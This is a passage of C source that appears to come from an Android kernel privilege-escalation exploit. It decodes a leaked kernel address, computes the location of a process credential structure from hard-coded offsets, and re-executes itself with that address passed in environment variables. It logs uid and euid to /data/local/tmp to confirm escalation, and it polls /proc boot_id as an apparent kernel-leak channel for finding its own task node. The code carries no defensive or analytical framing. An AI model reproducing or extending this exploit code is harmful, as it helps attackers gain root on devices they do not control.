        else if (*q >= 'a' && *q <= 'f') d = *q - 'a' + 10;
        else if (*q >= 'A' && *q <= 'F') d = *q - 'A' + 10;
        if (d < 0) continue;
        if ((hi & 1) == 0) bb[ni] = (unsigned char)(d << 4);
        else { bb[ni] |= (unsigned char)d; ni++; }
        hi++;
      }
      unsigned long long node = 0;
      for (int k = 7; k >= 0; k--) node = (node << 8) | bb[k];
      unsigned long long cred = node - 0x508ULL + 0x638ULL;
      { FILE *lg = fopen("/data/local/tmp/two.log","a");
        if (lg) { fprintf(lg,"node=%#llx cred=%#llx\n", node, cred); fclose(lg); } }
      printf("TWOPHASE node=%#llx cred=%#llx\n", node, cred); fflush(stdout);
      char cv[32]; snprintf(cv, sizeof cv, "0x%llx", cred);
      pid_t c = fork();
      if (c == 0) {
        setenv("KS_CRED", cv, 1);
        setenv("KS_TWOPHASE_CHILD", "1", 1);
        unsetenv("KS_TWOPHASE");
        unsetenv("KS_PARK");
        unsetenv("KS_W2");
        execv("/proc/self/exe", g_argv_g);
        _exit(127);
      }
      printf("TWOPHASE child=%d\n", (int)c); fflush(stdout);
      { FILE *lg = fopen("/data/local/tmp/two.log","a");
        if (lg) { fprintf(lg,"child=%d\n",(int)c); fclose(lg); } }
      sleep(240);
      { FILE *lg = fopen("/data/local/tmp/two.log","a");
        if (lg) { fprintf(lg,"PARENT pid=%d uid=%d euid=%d gid=%d\n",
                          (int)getpid(), getuid(), geteuid(), getgid()); fclose(lg); } }
      printf("PARENT uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid()); fflush(stdout);
      for (;;) sleep(3600);
    } }
  have_verdict:;
  printf("SURVIVED\n"); fflush(stdout);
  { const char *pk = getenv("KS_PARK");
    if (pk) {
      printf("PARKED pid=%d\n", (int)getpid()); fflush(stdout);
      { /* ★ 轮询 boot_id，取众数 ⇒ 自己的 tasks 节点 */
        const char *pl = getenv("KS_POLL");
        if (pl) {
          int n = atoi(pl); if (n <= 0) n = 200;
          char vals[256][40]; int cnt[256]; int nv = 0;
          for (int i = 0; i < n; i++) {
            char sb[64]; memset(sb,0,sizeof sb);
            FILE *sf = fopen("/proc/sys/kernel/random/boot_id","r");
            if (sf) { if (fgets(sb,sizeof sb,sf)) { char *nl=strchr(sb,'\n'); if(nl)*nl=0; } fclose(sf); }
            int k = -1;
            for (int j = 0; j < nv; j++) if (!strcmp(vals[j], sb)) { k = j; break; }
            if (k < 0 && nv < 256) { k = nv; strncpy(vals[k], sb, 39); cnt[k] = 0; nv++; }
            if (k >= 0) cnt[k]++;
            usleep(20000);
          }
          int best = 0;
          for (int j = 1; j < nv; j++) if (cnt[j] > cnt[best]) best = j;
          printf("POLL nv=%d best=%s cnt=%d/%d\n", nv, nv?vals[best]:"", nv?cnt[best]:0, n);
          fflush(stdout);
        }
      }
      { /* 等启动它的 shell 退出，然后读 boot_id ⇒ 自己的 tasks 节点 */
        int w = 30;
        const char *ws = getenv("KS_SELFDELAY"); if (ws) w = atoi(ws);
        sleep(w);
        char sb[64]; memset(sb,0,sizeof sb);
        FILE *sf = fopen("/proc/sys/kernel/random/boot_id","r");
        if (sf) { if (fgets(sb,sizeof sb,sf)) { char *nl=strchr(sb,'\n'); if(nl)*nl=0; } fclose(sf); }
        printf("SELFNODE=%s\n", sb); fflush(stdout);
      }
      for (;;) sleep(3600);
    } }
  sleep(2);
  return 0;
}
